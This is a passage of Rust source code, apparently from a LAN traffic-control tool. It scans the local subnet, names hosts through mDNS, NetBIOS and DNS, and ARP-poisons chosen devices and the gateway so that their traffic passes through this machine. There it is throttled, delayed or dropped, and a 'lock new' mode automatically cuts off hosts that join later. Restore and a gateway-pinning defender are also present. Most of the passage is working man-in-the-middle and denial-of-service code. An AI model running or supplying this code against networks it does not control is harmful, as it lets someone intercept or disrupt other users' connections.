                        engine.restore_all_with(&cap);
                        let pinned = {
                            let mut inner = engine.inner.lock();
                            if inner.session_id == session_id {
                                inner.adapter = None;
                                inner.targets.clear();
                                inner.hosts.clear();
                                inner.scan_active = false;
                                inner.defend = false;
                                inner.error = format!("Capture stopped unexpectedly: {msg}");
                                inner.pinned_neighbor.take()
                            } else {
                                None
                            }
                        };
                        if let Some((if_index, gw_ip)) = pinned {
                            let _ = adapter::clear_static_neighbor(if_index, &gw_ip);
                        }
                        break;
                    }
                }
            }
        })
    }

    /// Dedicated single-writer pacer thread so delayed frames are always released
    /// on schedule in strict FIFO order without packet reordering.
    fn spawn_pacer(
        self: &Arc<Self>,
        cap: Arc<Capture>,
        cancel: Arc<AtomicBool>,
    ) -> thread::JoinHandle<()> {
        let engine = Arc::clone(self);
        thread::spawn(move || {
            while !cancel.load(Ordering::Relaxed) {
                let active = engine.inner.lock().has_queued_lag_frames();
                if active {
                    engine.flush_queues(&cap);
                    thread::sleep(PACER_ACTIVE_POLL);
                } else {
                    thread::sleep(PACER_IDLE_POLL);
                }
            }
        })
    }

    fn spawn_maintainer(
        self: &Arc<Self>,
        cap: Arc<Capture>,
        cancel: Arc<AtomicBool>,
    ) -> thread::JoinHandle<()> {
        let engine = Arc::clone(self);
        thread::spawn(move || {
            while !cancel.load(Ordering::Relaxed) {
                engine.sync_targets_round(&cap);
                if !sleep_interruptible(POISON_INTERVAL, &cancel) {
                    break;
                }
            }
        })
    }

    /// Continuous subnet discovery in batches of 30 addresses.
    fn spawn_scanner(
        self: &Arc<Self>,
        cap: Arc<Capture>,
        cancel: Arc<AtomicBool>,
        session_id: u64,
    ) -> thread::JoinHandle<()> {
        let engine = Arc::clone(self);
        thread::spawn(move || {
            let mut tick: u64 = 0;
            while !cancel.load(Ordering::Relaxed) {
                if tick % 3 == 0 {
                    engine.scan_round_with(&cap, &cancel, session_id);
                }
                if tick % 30 == 0 {
                    engine.probe_services_with(&cap, &cancel, session_id);
                }
                if tick % 5 == 4 {
                    engine.resolve_names_with(&cancel, session_id);
                }
                if tick % 10 == 0 {
                    engine.refresh_gateway_mac();
                }
                engine.prune_offline();
                tick = tick.wrapping_add(1);
                if !sleep_interruptible(Duration::from_millis(700), &cancel) {
                    break;
                }
            }
        })
    }

    // -- scanning ------------------------------------------------------------

    fn scan_round_with(&self, cap: &Arc<Capture>, cancel: &AtomicBool, session_id: u64) {
        if cancel.load(Ordering::Relaxed) {
            return;
        }
        let (self_mac, self_ip, ips) = {
            let mut inner = self.inner.lock();
            if inner.session_id != session_id
                || inner.self_ip.is_unspecified()
                || inner.self_mac == [0u8; 6]
            {
                return;
            }
            let prefix = inner.prefix();
            let (ips, next_cursor) =
                scan_batch_ips(inner.self_ip, prefix, inner.scan_cursor, SCAN_BATCH);
            inner.scan_cursor = next_cursor;
            inner.scan_active = true;
            (inner.self_mac, inner.self_ip, ips)
        };

        let mut sent = 0usize;
        for target_ip in ips {
            if cancel.load(Ordering::Relaxed) {
                break;
            }
            let frame = net::arp_request(self_mac, self_ip, target_ip);
            if cap.send(&frame).is_ok() {
                sent += 1;
            }
        }
        self.tx.fetch_add(sent as u64, Ordering::Relaxed);
    }

    /// Subnet service discovery via mDNS multicast and unicast NetBIOS queries
    /// to known hosts whose hostname is still missing.
    fn probe_services_with(&self, cap: &Arc<Capture>, cancel: &AtomicBool, session_id: u64) {
        if cancel.load(Ordering::Relaxed) {
            return;
        }
        let (self_mac, self_ip, unnamed_targets) = {
            let inner = self.inner.lock();
            if inner.session_id != session_id
                || inner.self_ip.is_unspecified()
                || inner.self_mac == [0u8; 6]
            {
                return;
            }
            let targets: Vec<(Mac, Ipv4Addr)> = inner
                .hosts
                .values()
                .filter(|h| !h.is_self && h.online && h.hostname.is_empty())
                .filter_map(|h| {
                    let mac = net::parse_mac(&h.mac)?;
                    let ip = h.ip.parse::<Ipv4Addr>().ok()?;
                    (!net::is_zero(&mac) && !ip.is_unspecified()).then_some((mac, ip))
                })
                .take(128)
                .collect();
            (inner.self_mac, inner.self_ip, targets)
        };

        let mut sent = 0u64;
        if cap.send(&net::mdns_query(self_mac, self_ip)).is_ok() {
            sent += 1;
        }
        for (dst_mac, dst_ip) in unnamed_targets {
            if cancel.load(Ordering::Relaxed) {
                break;
            }
            if cap
                .send(&net::netbios_query_to(self_mac, dst_mac, self_ip, dst_ip, "*"))
                .is_ok()
            {
                sent += 1;
            }
        }
        if sent > 0 {
            self.tx.fetch_add(sent, Ordering::Relaxed);
        }
    }

    /// Fills in hostnames from the router's DNS (PTR records).
    ///
    /// Subprocess (`ipconfig`) and disk persistence always run OFF `inner.lock()`
    /// so packet forwarding is never stalled.
    fn resolve_names_with(&self, cancel: &AtomicBool, session_id: u64) {
        if cancel.load(Ordering::Relaxed) {
            return;
        }

        // Check schedule and whether DNS servers need discovery (off-lock).
        let need_dns_gw = {
            let inner = self.inner.lock();
            if inner.session_id != session_id || inner.next_name_sweep > Instant::now() {
                return;
            }
            if inner.dns_servers.is_empty() {
                Some(inner.gateway_ip)
            } else {
                None
            }
        };

        if let Some(gw_ip) = need_dns_gw {
            let discovered = resolver::system_servers(gw_ip);
            if cancel.load(Ordering::Relaxed) {
                return;
            }
            let mut inner = self.inner.lock();
            if inner.session_id != session_id {
                return;
            }
            if inner.dns_servers.is_empty() {
                inner.dns_servers = discovered;
            }
        }

        let (ips, servers) = {
            let mut inner = self.inner.lock();
            if inner.session_id != session_id || inner.dns_servers.is_empty() {
                return;
            }
            let servers = inner.dns_servers.clone();

            let ips: Vec<Ipv4Addr> = inner
                .hosts
                .values()
                .filter(|h| !h.is_self && h.hostname.is_empty())
                .filter_map(|h| h.ip.parse::<Ipv4Addr>().ok())
                .filter(|ip| !ip.is_unspecified())
                .take(128)
                .collect();

            if ips.is_empty() {
                inner.next_name_sweep = Instant::now() + Duration::from_secs(30);
                return;
            }
            inner.next_name_sweep = Instant::now() + Duration::from_secs(15);
            (ips, servers)
        };

        let names = resolver::resolve_many_cancellable(&ips, &servers, cancel);
        if cancel.load(Ordering::Relaxed) {
            return;
        }

        let mut to_persist: Vec<(String, String)> = Vec::new();
        {
            let mut inner = self.inner.lock();
            if inner.session_id != session_id {
                return;
            }
            for (ip, name) in names {
                let ip_str = ip.to_string();
                let Some(mac) = inner
                    .hosts
                    .values()
                    .find(|h| h.ip == ip_str && !h.is_self)
                    .map(|h| h.mac.clone())
                else {
                    continue;
                };
                if let Some(h) = inner.hosts.get_mut(&mac) {
                    if h.hostname.is_empty() {
                        h.hostname = name.clone();
                    }
                    if h.vendor == "Unknown" || h.vendor.is_empty() {
                        if let Some(m) = net::parse_mac(&mac) {
                            if let Some(v) = oui::vendor_for(&m, &h.hostname) {
                                let kind = oui::device_kind(&v).to_string();
                                h.vendor = v;
                                if h.kind == "device" {
                                    h.kind = kind;
                                }
                            }
                        }
                    }
                }
                to_persist.push((mac, name));
            }

            // Catch-up pass: ensure any host with a hostname has its vendor derived.
            for h in inner.hosts.values_mut() {
                if !h.hostname.is_empty() && (h.vendor == "Unknown" || h.vendor.is_empty()) {
                    if let Some(m) = net::parse_mac(&h.mac) {
                        if let Some(v) = oui::vendor_for(&m, &h.hostname) {
                            let kind = oui::device_kind(&v).to_string();
                            h.vendor = v;
                            if h.kind == "device" {
                                h.kind = kind;
                            }
                        }
                    }
                }
            }
        }

        // Persist discovered hostnames off `inner.lock()` so fsync never stalls packet routing.
        for (mac, name) in to_persist {
            store::remember_hostname(&mac, &name);
        }
    }

    fn refresh_gateway_mac(&self) {
        let (gw_ip, need) = {
            let inner = self.inner.lock();
            (
                inner.gateway_ip,
                !inner.gateway_mac_known || inner.gateway_mac == [0u8; 6],
            )
        };
        if gw_ip.is_unspecified() {
            return;
        }
        let Some(mac) = adapter::gateway_mac(&gw_ip.to_string()) else {
            return;
        };
        if net::is_zero(&mac) {
            return;
        }

        let mut alert: Option<(String, String)> = None;
        {
            let mut inner = self.inner.lock();
            if inner.defend && inner.gateway_mac_known && inner.gateway_mac != mac {
                let mac_str = net::mac_to_string(&mac);
                let now = Instant::now();
                let should_log = inner
                    .defend_log_times
                    .get(&mac_str)
                    .is_none_or(|t| now.duration_since(*t) >= DEFEND_LOG_COOLDOWN);
                if should_log {
                    inner.defend_log_times.insert(mac_str.clone(), now);
                    alert = Some((mac_str, net::mac_to_string(&inner.gateway_mac)));
                }
            } else if need || inner.gateway_mac != mac {
                inner.gateway_mac = mac;
                inner.gateway_mac_known = true;
            }
        }
        if let Some((mac_str, pinned)) = alert {
            store::log_event("defend", &mac_str, &gw_ip.to_string(), &pinned);
        }
    }

    fn prune_offline(&self) {
        let now = now_ms();
        let mut inner = self.inner.lock();
        for h in inner.hosts.values_mut() {
            if h.is_self {
                continue;
            }
            if now.saturating_sub(h.last_seen_ms) > 45_000 {
                h.online = false;
            }
        }
    }

    // -- frame handling ------------------------------------------------------

    fn handle_frame(self: &Arc<Self>, frame: &[u8], cap: &Arc<Capture>) {
        let Some(eth) = net::parse_eth(frame) else {
            return;
        };
        // Ignore our own injected frames BEFORE updating rx/throughput counters so
        // forwarded frames and probes are never double-counted.
        {
            let mut inner = self.inner.lock();
            if eth.src == inner.self_mac {
                return;
            }
            inner.bytes_window += frame.len() as u64;
        }
        self.rx.fetch_add(1, Ordering::Relaxed);

        match eth.ethertype {
            net::ETHERTYPE_ARP => {
                if let Some(arp) = net::parse_arp(&frame[eth.payload_offset..]) {
                    self.learn_arp(&arp, &eth);
                }
            }
            net::ETHERTYPE_IPV4 => {
                let payload = &frame[eth.payload_offset..];
                let Some(ip) = net::parse_ipv4(payload) else {
                    return;
                };
                // Keep active hosts marked online when they transmit IPv4 traffic.
                self.mark_host_seen_by_mac(&eth.src);
                // The IP total length is authoritative; anything past it is
                // Ethernet padding and must not be parsed as a UDP datagram.
                let end = ip.total_len.min(payload.len()).max(ip.header_len);
                let payload = &payload[..end];
                if ip.proto == 17 {
                    self.inspect_udp(&payload[ip.header_len..], &eth, &ip);
                }
                self.route_frame(frame, &eth, &ip, cap);
            }
            _ => {}
        }
    }

    fn mark_host_seen_by_mac(&self, mac: &Mac) {
        let key = net::mac_to_string(mac);
        let now = now_ms();
        let mut inner = self.inner.lock();
        if let Some(h) = inner.hosts.get_mut(&key) {
            if !h.online || now.saturating_sub(h.last_seen_ms) >= 2_000 {
                h.online = true;
                h.last_seen_ms = now;
            }
        }
    }

    fn learn_arp(&self, arp: &net::ArpView, _eth: &net::EthView) {
        if net::is_zero(&arp.sender_mac) || !net::is_unicast(&arp.sender_mac) {
            return;
        }
        if arp.sender_ip.is_unspecified()
            || arp.sender_ip.is_loopback()
            || arp.sender_ip.is_broadcast()
            || arp.sender_ip.is_multicast()
        {
            return;
        }
        let (self_ip, self_mac) = {
            let inner = self.inner.lock();
            (inner.self_ip, inner.self_mac)
        };
        if arp.sender_mac == self_mac || arp.sender_ip == self_ip {
            return;
        }

        let ip_str = arp.sender_ip.to_string();
        let mac_str = net::mac_to_string(&arp.sender_mac);

        // Gateway discovery & gateway-protection anomaly logging.
        let mut defend_alert: Option<String> = None;
        {
            let mut inner = self.inner.lock();
            if arp.sender_ip == inner.gateway_ip && inner.gateway_mac != arp.sender_mac {
                let pinned = inner.gateway_mac_known && inner.defend;
                if !pinned {
                    inner.gateway_mac = arp.sender_mac;
                    inner.gateway_mac_known = true;
                } else {
                    let now = Instant::now();
                    let should_log = inner
                        .defend_log_times
                        .get(&mac_str)
                        .is_none_or(|t| now.duration_since(*t) >= DEFEND_LOG_COOLDOWN);
                    if should_log {
                        inner.defend_log_times.insert(mac_str.clone(), now);
                        defend_alert = Some(net::mac_to_string(&inner.gateway_mac));
                    }
                }
            }
        }
        if let Some(pinned_mac) = defend_alert {
            store::log_event("defend", &mac_str, &ip_str, &pinned_mac);
        }

        self.touch_host(&ip_str, &mac_str, 0);
    }

    fn inspect_udp(self: &Arc<Self>, udp_payload: &[u8], eth: &net::EthView, ip: &net::IpView) {
        let Some(udp) = net::parse_udp(udp_payload) else {
            return;
        };

        match (udp.src_port, udp.dst_port) {
            (68, 67) => {
                // Only client->server DHCP messages carry the client's own MAC as `eth.src`.
                if let Some((hostname, vendor_hint)) = net::parse_dhcp_hostname(udp.payload) {
                    let mac = net::mac_to_string(&eth.src);
                    let ip_str = ip.src.to_string();
                    if let Some(name) = hostname {
                        self.set_hostname(&ip_str, &mac, &name);
                    }
                    if let Some(v) = vendor_hint {
                        let mut inner = self.inner.lock();
                        if let Some(h) = inner.hosts.get_mut(&mac) {
                            if h.vendor.is_empty() || h.vendor == "Unknown" {
                                h.vendor = v;
                            }
                        }
                    }
                }
            }
            (5353, _) | (_, 5353) => {
                // A device's own answer carries its announced name and its
                // address; queries are noise.
                if udp.src_port == 5353 {
                    if let Some(names) = net::parse_dns_a_records(udp.payload) {
                        if let Some(name) = names.first().map(|n| net::tidy_hostname(n)) {
                            if !name.is_empty() && !name.eq_ignore_ascii_case("services") {
                                let mac = net::mac_to_string(&eth.src);
                                self.set_hostname(&ip.src.to_string(), &mac, &name);
                            }
                        }
                    }
                }
            }
            (137, _) | (_, 137) => {
                // NetBIOS node-status responses: the Windows/Samba name source.
                if udp.src_port == 137 {
                    if let Some(name) = net::parse_netbios_name(udp.payload) {
                        let mac = net::mac_to_string(&eth.src);
                        self.set_hostname(&ip.src.to_string(), &mac, &name);
                    }
                }
            }
            _ => {}
        }
    }

    /// User-space L2 frame relay: applies token-bucket rate limiting and latency queues.
    fn route_frame(
        self: &Arc<Self>,
        frame: &[u8],
        eth: &net::EthView,
        ip: &net::IpView,
        cap: &Arc<Capture>,
    ) {
        let action = {
            let mut inner = self.inner.lock();
            inner.decide_route(frame, eth, ip, Instant::now())
        };

        match action {
            RouteAction::Ignore => {}
            RouteAction::Drop => {
                self.dropped.fetch_add(1, Ordering::Relaxed);
            }
            RouteAction::Queued { overflow_dropped } => {
                if overflow_dropped > 0 {
                    self.dropped.fetch_add(overflow_dropped, Ordering::Relaxed);
                }
            }
            RouteAction::SendNow { dst_mac, src_mac } => {
                let mut out = frame.to_vec();
                net::rewrite_eth(&mut out, dst_mac, src_mac);
                if cap.send(&out).is_ok() {
                    self.tx.fetch_add(1, Ordering::Relaxed);
                }
            }
        }
    }

    /// Releases frames whose lag deadline has passed.
    fn flush_queues(&self, cap: &Arc<Capture>) {
        let now = Instant::now();
        let mut due: Vec<Vec<u8>> = Vec::new();
        let mut overflow: u64 = 0;
        {
            let mut inner = self.inner.lock();
            for target in inner.targets.values_mut() {
                while let Some((_, deadline)) = target.shaper.queue_in.front() {
                    if *deadline <= now {
                        if let Some((f, _)) = target.shaper.queue_in.pop_front() {
                            due.push(f);
                        }
                    } else {
                        break;
                    }
                }
                while let Some((_, deadline)) = target.shaper.queue_out.front() {
                    if *deadline <= now {
                        if let Some((f, _)) = target.shaper.queue_out.pop_front() {
                            due.push(f);
                        }
                    } else {
                        break;
                    }
                }
                while target.shaper.queue_in.len() > MAX_LAG_QUEUE {
                    target.shaper.queue_in.pop_front();
                    overflow += 1;
                }
                while target.shaper.queue_out.len() > MAX_LAG_QUEUE {
                    target.shaper.queue_out.pop_front();
                    overflow += 1;
                }
            }
        }
        if overflow > 0 {
            self.dropped.fetch_add(overflow, Ordering::Relaxed);
        }
        for f in due {
            if cap.send(&f).is_ok() {
                self.tx.fetch_add(1, Ordering::Relaxed);
            }
        }
    }

    // -- poisoning -----------------------------------------------------------

    /// One poison round for every active target, in both directions.
    fn sync_targets_round(&self, cap: &Arc<Capture>) {
        let (gw_ip, gw_mac, gw_known, self_mac) = {
            let inner = self.inner.lock();
            (inner.gateway_ip, inner.gateway_mac, inner.gateway_mac_known, inner.self_mac)
        };
        if !gw_known || gw_ip.is_unspecified() {
            return;
        }

        let targets: Vec<(String, String)> = {
            let inner = self.inner.lock();
            inner
                .targets
                .iter()
                .filter(|(_, t)| t.active)
                .map(|(mac, t)| (t.ip.clone(), mac.clone()))
                .collect()
        };

        for (ip, mac) in targets {
            let Some(vmac) = net::parse_mac(&mac) else {
                continue;
            };
            let Ok(vip) = ip.parse::<Ipv4Addr>() else {
                continue;
            };
            if vip.is_unspecified() || vmac == [0u8; 6] {
                continue;
            }

            // victim: "gateway is at my MAC"
            let to_victim = net::arp_poison(self_mac, gw_ip, vmac, vip);
            // gateway: "victim is at my MAC"
            let to_gateway = net::arp_poison(self_mac, vip, gw_mac, gw_ip);

            let _ = cap.send(&to_victim);
            let _ = cap.send(&to_gateway);
            self.tx.fetch_add(2, Ordering::Relaxed);
        }
    }

    fn sync_one_target(&self, cap: &Arc<Capture>, mac: &str, ip: &str) {
        let (gw_ip, gw_mac, gw_known, self_mac) = {
            let inner = self.inner.lock();
            (
                inner.gateway_ip,
                inner.gateway_mac,
                inner.gateway_mac_known,
                inner.self_mac,
            )
        };
        if !gw_known || gw_ip.is_unspecified() {
            return;
        }
        let Some(vmac) = net::parse_mac(mac) else {
            return;
        };
        let Ok(vip) = ip.parse::<Ipv4Addr>() else {
            return;
        };
        if vip.is_unspecified() || vmac == [0u8; 6] {
            return;
        }
        let _ = cap.send(&net::arp_poison(self_mac, gw_ip, vmac, vip));
        let _ = cap.send(&net::arp_poison(self_mac, vip, gw_mac, gw_ip));
        self.tx.fetch_add(2, Ordering::Relaxed);
    }

    fn restore_all_with(&self, cap: &Arc<Capture>) {
        let (gw_ip, gw_mac, gw_known, targets, queued) = {
            let mut inner = self.inner.lock();
            let mut queued = Vec::new();
            for t in inner.targets.values_mut() {
                queued.extend(t.shaper.drain_queued_frames());
            }
            let targets: Vec<(String, String)> = inner
                .targets
                .iter()
                .filter(|(_, t)| t.active)
                .map(|(mac, t)| (t.ip.clone(), mac.clone()))
                .collect();
            (
                inner.gateway_ip,
                inner.gateway_mac,
                inner.gateway_mac_known,
                targets,
                queued,
            )
        };
        for f in queued {
            if cap.send(&f).is_ok() {
                self.tx.fetch_add(1, Ordering::Relaxed);
            }
        }
        if !gw_known {
            return;
        }

        for (ip, mac) in targets {
            let Some(vmac) = net::parse_mac(&mac) else {
                continue;
            };
            let Ok(vip) = ip.parse::<Ipv4Addr>() else {
                continue;
            };
            for _ in 0..3 {
                let _ = cap.send(&net::arp_restore(gw_mac, gw_ip, vmac, vip));
                let _ = cap.send(&net::arp_restore(vmac, vip, gw_mac, gw_ip));
            }
        }
    }

    // -- host table ----------------------------------------------------------

    fn touch_host(&self, ip: &str, mac: &str, rtt: u32) {
        let Some(parsed_mac) = net::parse_mac(mac) else {
            return;
        };
        let mac_key = net::mac_to_string(&parsed_mac);
        let valid_ip = is_valid_host_ip(ip);

        let mut inner = self.inner.lock();

        let is_new = !inner.hosts.contains_key(&mac_key);
        if is_new {
            if !valid_ip {
                return;
            }
            inner.next_name_sweep = Instant::now();
            let hostname = store::cached_hostname(&mac_key).unwrap_or_default();

            let vendor = oui::vendor_for(&parsed_mac, &hostname)
                .unwrap_or_else(|| "Unknown".to_string());

            let kind = if vendor == "Unknown" {
                "device"
            } else {
                oui::device_kind(&vendor)
            };

            let ip_addr = ip.parse::<Ipv4Addr>().unwrap_or(Ipv4Addr::UNSPECIFIED);
            let is_gateway = ip_addr == inner.gateway_ip && !inner.gateway_ip.is_unspecified();
            let is_self = parsed_mac == inner.self_mac || ip_addr == inner.self_ip;

            inner.hosts.insert(
                mac_key.clone(),
                Host {
                    ip: ip.to_string(),
                    mac: mac_key.clone(),
                    hostname,
                    vendor,
                    kind: kind.to_string(),
                    online: true,
                    last_seen_ms: now_ms(),
                    is_gateway,
                    is_self,
                    rtt_ms: rtt,
                    cut: false,
                    speed: 100,
                    lag_in: 0,
                    lag_out: 0,
                },
            );

            // Lock-new policy: isolate newly detected LAN hosts automatically,
            // while ALWAYS refusing to touch the gateway or this machine.
            if inner.lock_new
                && !is_gateway
                && !is_self
                && !inner.known_before_lock.contains(&mac_key)
            {
                let link_bps = inner.link_bps;
                let ip_owned = ip.to_string();
                inner.targets.insert(
                    mac_key.clone(),
                    Target {
                        ip: ip_owned.clone(),
                        ip_addr,
                        mac_bytes: parsed_mac,
                        shaper: Shaper::new_with_speed(0, link_bps, Instant::now()),
                        active: true,
                    },
                );
                drop(inner);
                if let Some(cap) = self.active_capture() {
                    self.sync_one_target(&cap, &mac_key, &ip_owned);
                }
                store::log_event("lock_new", &mac_key, &ip_owned, "blocked on join");
                return;
            }
        } else if let Some(h) = inner.hosts.get_mut(&mac_key) {
            h.online = true;
            h.last_seen_ms = now_ms();
            if valid_ip && h.ip != ip {
                h.ip = ip.to_string();
            }
            if rtt > 0 {
                h.rtt_ms = rtt;
            }
            if h.vendor == "Unknown" && !h.hostname.is_empty() {
                if let Some(v) = oui::vendor_for(&parsed_mac, &h.hostname) {
                    let kind = oui::device_kind(&v).to_string();
                    h.vendor = v;
                    if h.kind == "device" {
                        h.kind = kind;
                    }
                }
            }
        }

        // Keep target IPs in sync (never clobbering with 0.0.0.0).
        if valid_ip {
            if let Some(t) = inner.targets.get_mut(&mac_key) {
                t.ip = ip.to_string();
                if let Ok(v4) = ip.parse::<Ipv4Addr>() {
                    t.ip_addr = v4;
                }
            }
        }
    }

    fn set_hostname(&self, ip: &str, mac: &str, hostname: &str) {
        if hostname.is_empty() {
            return;
        }
        let Some(parsed_mac) = net::parse_mac(mac) else {
            return;
        };
        let mac_key = net::mac_to_string(&parsed_mac);
        let valid_ip = is_valid_host_ip(ip);

        store::remember_hostname(&mac_key, hostname);
        let mut inner = self.inner.lock();
        if let Some(h) = inner.hosts.get_mut(&mac_key) {
            // Do not let a late, worse answer overwrite a good name.
            if h.hostname.is_empty() {
                h.hostname = hostname.to_string();
            }
            if valid_ip && h.ip != ip {
                h.ip = ip.to_string();
            }
            if h.vendor == "Unknown" || h.vendor.is_empty() {
                if let Some(v) = oui::vendor_for(&parsed_mac, hostname) {
                    let kind = oui::device_kind(&v).to_string();
                    h.vendor = v;
                    if h.kind == "device" {
                        h.kind = kind;
                    }
                }
            }
        } else if valid_ip {
            drop(inner);
            self.touch_host(ip, &mac_key, 0);
            let mut inner = self.inner.lock();
            if let Some(h) = inner.hosts.get_mut(&mac_key) {
                if h.hostname.is_empty() {
                    h.hostname = hostname.to_string();
                }
            }
        }
    }

    // -- public control surface ---------------------------------------------

    pub fn devices(&self) -> Vec<Host> {
        let inner = self.inner.lock();
        let mut out: Vec<Host> = inner.hosts.values().cloned().collect();

        // Project live target state onto the host rows.
        let mut projected = Vec::with_capacity(out.len());
        for mut h in out.drain(..) {
            if let Some(t) = inner.targets.get(&h.mac) {
                h.speed = t.shaper.speed;
                h.cut = t.active && t.shaper.speed == 0;
                h.lag_in = t.shaper.lag_in_ms;
                h.lag_out = t.shaper.lag_out_ms;
            }
            projected.push(h);
        }

        projected.sort_by(|a, b| {
            b.is_gateway
                .cmp(&a.is_gateway)
                .then(b.is_self.cmp(&a.is_self))
                .then(a.ip_sort_key().cmp(&b.ip_sort_key()))
                .then(a.mac.cmp(&b.mac))
        });
        projected
    }

    pub fn status(&self) -> EngineStatus {
        let inner = self.inner.lock();
        let rx = self.rx.load(Ordering::Relaxed);
        let tx = self.tx.load(Ordering::Relaxed);
        EngineStatus {
            running: inner.adapter.is_some(),
            adapter: inner.adapter.clone(),
            gateway_ip: inner.gateway_ip.to_string(),
            gateway_mac: net::mac_to_string(&inner.gateway_mac),
            self_mac: net::mac_to_string(&inner.self_mac),
            self_ip: inner.self_ip.to_string(),
            host_count: inner.hosts.len(),
            target_count: inner.targets.values().filter(|t| t.active).count(),
            lock_new: inner.lock_new,
            defend: inner.defend,
            rx_packets: rx,
            tx_packets: tx,
            dropped_packets: self.dropped.load(Ordering::Relaxed),
            throughput_bps: inner.throughput,
            oui_entries: oui::table_len(),
            error: inner.error.clone(),
        }
    }

    /// Recomputes the smoothed throughput figure shown in the header.
    pub fn tick_throughput(&self) {
        let mut inner = self.inner.lock();
        let elapsed = inner.window_start.elapsed().as_secs_f64();
        if elapsed < 0.4 {
            return;
        }
        let bits = inner.bytes_window as f64 * 8.0;
        let instant = (bits / elapsed) as u64;
        // Exponential moving average keeps the number readable.
        inner.throughput = if inner.throughput == 0 {
            instant
        } else {
            (inner.throughput as f64 * 0.6 + instant as f64 * 0.4) as u64
        };
        inner.bytes_window = 0;
        inner.window_start = Instant::now();
    }

    fn apply_target_transition(&self, mutation: TargetMutation, kind: &str) {
        let cap = self.active_capture();
        match mutation.transition {
            TargetTransition::Activated => {
                if let Some(cap) = cap {
                    self.sync_one_target(&cap, &mutation.canonical_mac, &mutation.host_ip);
                }
            }
            TargetTransition::Deactivated {
                target,
                queued_frames,
            } => {
                if let Some(cap) = cap {
                    for f in queued_frames {
                        if cap.send(&f).is_ok() {
                            self.tx.fetch_add(1, Ordering::Relaxed);
                        }
                    }
                    self.restore_one_with(&cap, &mutation.canonical_mac, &target);
                }
            }
            TargetTransition::Updated | TargetTransition::Unchanged => {}
        }
        store::log_event(
            kind,
            &mutation.canonical_mac,
            &mutation.host_ip,
            &mutation.detail,
        );
    }

    pub fn set_speed(&self, mac: &str, speed: u8) -> Result<(), String> {
        let _ctrl = self.control_lock.lock();
        if !self.is_attached() {
            return Err("Not attached to an adapter".into());
        }
        let mutation = {
            let mut inner = self.inner.lock();
            inner.apply_speed_change(mac, speed, Instant::now())?
        };
        self.apply_target_transition(mutation, "speed");
        Ok(())
    }

    pub fn set_lag(
        &self,
        mac: &str,
        inbound: Option<u32>,
        outbound: Option<u32>,
    ) -> Result<(), String> {
        let _ctrl = self.control_lock.lock();
        if !self.is_attached() {
            return Err("Not attached to an adapter".into());
        }
        let mutation = {
            let mut inner = self.inner.lock();
            inner.apply_lag_change(mac, inbound, outbound, Instant::now())?
        };
        self.apply_target_transition(mutation, "lag");
        Ok(())
    }

    pub fn reset_target(&self, mac: &str) -> Result<(), String> {
        let _ctrl = self.control_lock.lock();
        let canonical = net::parse_mac(mac)
            .map(|m| net::mac_to_string(&m))
            .unwrap_or_else(|| mac.to_uppercase());
        let removed = {
            let mut inner = self.inner.lock();
            inner.targets.remove(&canonical)
        };
        if let Some(mut t) = removed {
            let queued = t.shaper.drain_queued_frames();
            if let Some(cap) = self.active_capture() {
                for f in queued {
                    if cap.send(&f).is_ok() {
                        self.tx.fetch_add(1, Ordering::Relaxed);
                    }
                }
                self.restore_one_with(&cap, &canonical, &t);
            }
            store::log_event("restore", &canonical, &t.ip, "reset");
        }
        Ok(())
    }

    fn restore_one_with(&self, cap: &Arc<Capture>, mac: &str, target: &Target) {
        let (gw_ip, gw_mac, gw_known) = {
            let inner = self.inner.lock();
            (inner.gateway_ip, inner.gateway_mac, inner.gateway_mac_known)
        };
        if !gw_known {
            return;
        }
        let Some(vmac) = net::parse_mac(mac) else {
            return;
        };
        let Ok(vip) = target.ip.parse::<Ipv4Addr>() else {
            return;
        };
        let mut sent = 0u64;
        for _ in 0..4 {
            if cap.send(&net::arp_restore(gw_mac, gw_ip, vmac, vip)).is_ok() {
                sent += 1;
            }
            if cap.send(&net::arp_restore(vmac, vip, gw_mac, gw_ip)).is_ok() {
                sent += 1;
            }
        }
        if sent > 0 {
            self.tx.fetch_add(sent, Ordering::Relaxed);
        }
    }

    pub fn reset_all(&self) {
        let _ctrl = self.control_lock.lock();
        let targets: Vec<(String, Target)> = {
            let mut inner = self.inner.lock();
            inner.targets.drain().collect()
        };
        let cap = self.active_capture();
        for (mac, mut t) in targets {
            let queued = t.shaper.drain_queued_frames();
            if let Some(ref cap) = cap {
                for f in queued {
                    if cap.send(&f).is_ok() {
                        self.tx.fetch_add(1, Ordering::Relaxed);
                    }
                }
                self.restore_one_with(cap, &mac, &t);
            }
            store::log_event("restore", &mac, &t.ip, "bulk restore");
        }
    }

    pub fn set_lock_new(&self, on: bool) {
        let mut inner = self.inner.lock();
        inner.lock_new = on;
        if on {
            inner.known_before_lock = inner.hosts.keys().cloned().collect();
        } else {
            inner.known_before_lock.clear();
        }
        drop(inner);
        store::log_event("lock_new", "", "", if on { "enabled" } else { "disabled" });
    }

    pub fn set_defend(&self, on: bool) -> Result<(), String> {
        let _ctrl = self.control_lock.lock();
        let (session_id, attached, if_index, gw_ip, mut gw_mac, mut gw_known, existing_pin) = {
            let inner = self.inner.lock();
            (
                inner.session_id,
                inner.adapter.is_some(),
                inner.adapter.as_ref().map(|a| a.if_index).unwrap_or(0),
                inner.gateway_ip,
                inner.gateway_mac,
                inner.gateway_mac_known && !net::is_zero(&inner.gateway_mac),
                inner.pinned_neighbor.clone(),
            )
        };

        if on {
            if !attached {
                return Err("Attach an adapter before enabling ARP Defender".into());
            }
            if gw_ip.is_unspecified() {
                return Err("No gateway discovered on the active adapter".into());
            }
            if !gw_known {
                if let Some(m) = adapter::gateway_mac(&gw_ip.to_string())
                    .or_else(|| adapter::resolve_mac_via_ping(&gw_ip.to_string()))
                {
                    if !net::is_zero(&m) {
                        gw_mac = m;
                        gw_known = true;
                        let mut inner = self.inner.lock();
                        if inner.session_id == session_id {
                            inner.gateway_mac = m;
                            inner.gateway_mac_known = true;
                        }
                    }
                }
            }
            if !gw_known {
                return Err("Gateway MAC not yet resolved; try again in a moment".into());
            }
            let gw_ip_s = gw_ip.to_string();
            let gw_mac_s = net::mac_to_string(&gw_mac);
            adapter::set_static_neighbor(if_index, &gw_ip_s, &gw_mac_s)?;

            let still_same_session = {
                let mut inner = self.inner.lock();
                if inner.session_id == session_id && inner.adapter.is_some() {
                    inner.defend = true;
                    inner.pinned_neighbor = Some((if_index, gw_ip_s.clone()));
                    true
                } else {
                    false
                }
            };
            if !still_same_session {
                let _ = adapter::clear_static_neighbor(if_index, &gw_ip_s);
                return Err("Adapter detached while enabling ARP Defender".into());
            }
            store::log_event("defend", &gw_mac_s, &gw_ip_s, "enabled");
            Ok(())
        } else {
